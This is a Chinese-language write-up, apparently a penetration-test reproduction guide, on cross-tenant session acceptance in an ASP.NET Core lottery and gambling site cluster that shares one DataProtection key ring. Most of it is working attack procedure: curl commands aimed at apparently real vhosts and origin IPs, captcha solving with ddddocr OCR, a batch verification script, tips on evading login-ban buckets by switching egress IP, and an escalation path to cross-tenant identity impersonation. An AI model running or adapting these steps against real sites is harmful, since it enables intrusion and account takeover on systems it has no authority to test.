# 旧 IIS/ASP.NET Core 彩票站群：多租户 vhost 共享 DataProtection key ring 与服务器端会话

## 一句话结论
同一运营方的站群内，任一租户下发的 `.AspNetCore.Session` Cookie 在其余全部租户（含跨主机、跨前端构建）上被服务端正常解密并加载 —— 租户之间没有会话信任边界。验证码状态机（State=3 / State=5）是零成本的判定探针，不需要任何账号。

## 适用面 / 指纹
- `Server: Microsoft-IIS/10.0` + ASP.NET Core，旧构建彩票/博彩站群，会员端 + WebForms/MVC 混合后台
- Cookie 名 `.AspNetCore.Session`，值以 `CfDJ8` 开头（DataProtection 加密的 session key，约 220~260 字符）
- 会员端取码：`GET /Free/VCode` → 200 `image/jpeg`（约 1.4~1.7KB），同响应 `Set-Cookie: .AspNetCore.Session=...`
- 登录提交：`POST /Member/AjaxLogin`，body `account=&password=&code=&mfacode=`，头 `X-Requested-With: XMLHttpRequest`
  - `{"State":3,"Msg":"登录出错","Url":"/Home/Indexx"}` → **200 / 182B**：会话被认、图码被接受（账号或口令错）
  - `{"State":5,"Msg":"请输入正确的验证码!","Url":...}` → **200 / 198B**：会话未被认 → 图码失效
- 同族 vhost 命名形如 `<8位数字>-<4位字母>.<父域>`；同父域或相邻父域下多个租户常落在同一/相邻源站 IP
- 两种前端构建（如 7761B / 12579B）可以共享同一 key ring，构建不同不代表部署隔离

## 前置条件
1. 直连源站 443，**必须钉 SNI + Host**：`--resolve <vhost>:443:<ip>` 加 `-H "Host: <vhost>"`。裸 IP 会落到默认站或 404。
2. 关掉本机代理：`--noproxy "*"`（否则解析/SNI 被本地代理改道，打到错误源站）。
3. `ddddocr` 能识别 4 位数字图码（本族为 4 位数字，几乎稳定）。
4. **无需任何账号**：匿名会话即可证明"共享"本身。
5. 每发间隔 ≥1.6s。同一出口对 `/Member/AjaxLogin` 连投错口令 7~9 发可能进 IP 封禁桶，403 页伪装成「访问地区受限」。区分：正常页 200 + ≈7KB；封禁页 403 + ≈1KB。

## 复现步骤（3 步 + 1 个负控）

### 0) 在源租户取会话 S1 与该会话绑定的图码
```bash
curl.exe -sk --noproxy "*" --http1.1 \
  --resolve <VHOST_A>:443:<IP_A> \
  -c jar.txt -D hdr.txt -o vcode.jpg \
  https://<VHOST_A>/Free/VCode
# 期望：200 + Set-Cookie: .AspNetCore.Session=CfDJ8...   （记为 S1）
python -c "import ddddocr;print(ddddocr.DdddOcr(show_ad=False).classification(open('vcode.jpg','rb').read()))"
# → 4 位数字 code
```

### 1) 正控：源租户上 S1 被认、图码被接受
```bash
curl.exe -sk --noproxy "*" --http1.1 \
  --resolve <VHOST_A>:443:<IP_A> \
  -H "Host: <VHOST_A>" \
  -b ".AspNetCore.Session=<S1>" \
  -H "X-Requested-With: XMLHttpRequest" \
  -H "Content-Type: application/x-www-form-urlencoded" \
  --data 'account=nonexistent_acct_zz&password=<REDACTED>&code=<CODE>&mfacode=' \
  https://<VHOST_A>/Member/AjaxLogin
# 期望：200 / 182B / {"State":3,"Msg":"登录出错","Url":"/Home/Indexx",...}
```
> 用不存在账号 + 故意错口令，保证零副作用、不触发任何账号侧状态变化。

### 2) 跨租户 / 跨主机：同一个 S1 + 该租户新取的图码
```bash
# 2a 换 vhost（可换到另一台主机），仍然带 S1 取码
curl.exe -sk --noproxy "*" --http1.1 \
  --resolve <VHOST_B>:443:<IP_B> \
  -H "Host: <VHOST_B>" -b ".AspNetCore.Session=<S1>" -o vcode2.jpg \
  https://<VHOST_B>/Free/VCode

# 2b 用该租户现取的码提交
curl.exe -sk --noproxy "*" --http1.1 \
  --resolve <VHOST_B>:443:<IP_B> \
  -H "Host: <VHOST_B>" \
  -b ".AspNetCore.Session=<S1>" \
  -H "X-Requested-With: XMLHttpRequest" \
  -H "Content-Type: application/x-www-form-urlencoded" \
  --data 'account=nonexistent_acct_zz&password=<REDACTED>&code=<CODE_B>&mfacode=' \
  https://<VHOST_B>/Member/AjaxLogin
# 期望：与源租户逐字节同形 200 / 182B / {"State":3,...}
```

**附加判据（比 body 更硬）**：若 Cookie 无法解密，ASP.NET Core 会**重新下发** `Set-Cookie: .AspNetCore.Session=...`。跨租户响应里**没有**新的 Set-Cookie、且状态从 5 变 3，才说明 key ring 真共享；反之是新会话，不成立。

### 3) 负控（必做）：同一枚码脱离 S1
同 vhost、同 body，**只去掉 `-b`**：
```bash
curl.exe -sk --noproxy "*" --http1.1 --resolve <VHOST_B>:443:<IP_B> \
  -H "Host: <VHOST_B>" \
  -H "X-Requested-With: XMLHttpRequest" \
  -H "Content-Type: application/x-www-form-urlencoded" \
  --data 'account=nonexistent_acct_zz&password=<REDACTED>&code=<CODE_B>&mfacode=' \
  https://<VHOST_B>/Member/AjaxLogin
# 期望：200 / 198B / {"State":5,"Msg":"请输入正确的验证码!"}
```
只有负控稳定回 5，才证明第 2 步的 3 来自"会话被跨租户接受"，而不是图码本身、全局拦截或随机分支。

### 4) 影响边界自检（报告里必须诚实标注）
```bash
curl.exe -sk --noproxy "*" --http1.1 --resolve <VHOST>:443:<IP> \
  -H "Host: <VHOST>" -b ".AspNetCore.Session=<S1>" \
  -H "X-Requested-With: XMLHttpRequest" -X POST https://<VHOST>/Member/Online
```
带 S1 与不带 Cookie 各一发：若**都是 401 / Content-Length: 0**，说明会话里没有身份 —— 共享的是会话键环，不是已认证用户，本轮未取得数据面。此时如实标 medium：**共享一旦配上任意一条低权会员/代理凭据（字典车道、账号轴、同族 AjaxLogin 任一命中），立即升级为跨租户身份冒用（high）**。

## 批量验证脚本骨架
```python
import subprocess, json, time, hashlib
TARGETS = [  # (vhost, ip)
    ("27832858-lys8.mm5555.co", "177.4.34.52"),
    ("68014939-lys8.cc5555.co", "177.4.34.52"),
    # ...
    ("69820165-lys8.mm5555.co", "206.119.87.20"),
]
def req(vhost, ip, path, cookie=None, data=None):
    cmd = ["curl.exe","-sk","--noproxy","*","--http1.1","-m","20",
           "--resolve",f"{vhost}:443:{ip}","-H",f"Host: {vhost}",
           "-D","-","-o","body.bin",f"https://{vhost}{path}"]
    if cookie: cmd += ["-b", f".AspNetCore.Session={cookie}"]
    if data:   cmd += ["-H","X-Requested-With: XMLHttpRequest",
                       "-H","Content-Type: application/x-www-form-urlencoded",
                       "--data", data]
    out = subprocess.run(cmd, capture_output=True).stdout.decode(errors="ignore")
    body = open("body.bin","rb").read()
    status = out.split("\r\n")[0]
    setck = [l for l in out.split("\r\n") if l.lower().startswith("set-cookie:")]
    return status, len(body), hashlib.sha1(body).hexdigest().upper(), setck, body

# 1) 取 S1 + 码（OCR 用 ddddocr） 2) 正控 3) 每个目标带 S1 取码+提交 4) 负控不带 Cookie
```
判读：正控与 1..N 个目标都是 `200/182B/SHA1 E544120527...` + 无新 Set-Cookie，且负控全部 `200/198B/SHA1 AFD0B9C384...` → 共享成立。

## 常见失败原因
| 现象 | 原因 |
|---|---|
| 404 / 落到完全不相关的页面 | 裸 IP 未钉 Host/SNI |
| 连接被重置 / 打到 CDN | 本机代理未关（缺 `--noproxy "*"`） |
| 每个 vhost 都一直 State=5 | 该 vhost 是独立部署（不同 key ring）；或图码不是本会话取的（图码绑在会话上，必须现取） |
| 403 + ≈1KB「访问地区受限」 | 出口 IP 进了登录失败封禁桶，换出口；不是地区封锁 |
| 跨租户响应重新 Set-Cookie | 解密失败 → 不共享（只是普通的新会话） |
| S1 突然失效 | 会话过期或同会话被顶号，重取 |

## 影响与利用路径
- 直接影响：租户间会话隔离失效 → 会话固定/会话投毒面扩大；任一租户被攻破，其会话可直接搬到其它租户。
- 升级路径：拿到任意一条低权会员/代理凭据（登录任一站）→ 在所有租户上同权 → 横向串站、跨租户数据面访问（high）。
- 报告中必须写清证据边界：匿名会话只证明"键环共享"，不等于已取得认证身份。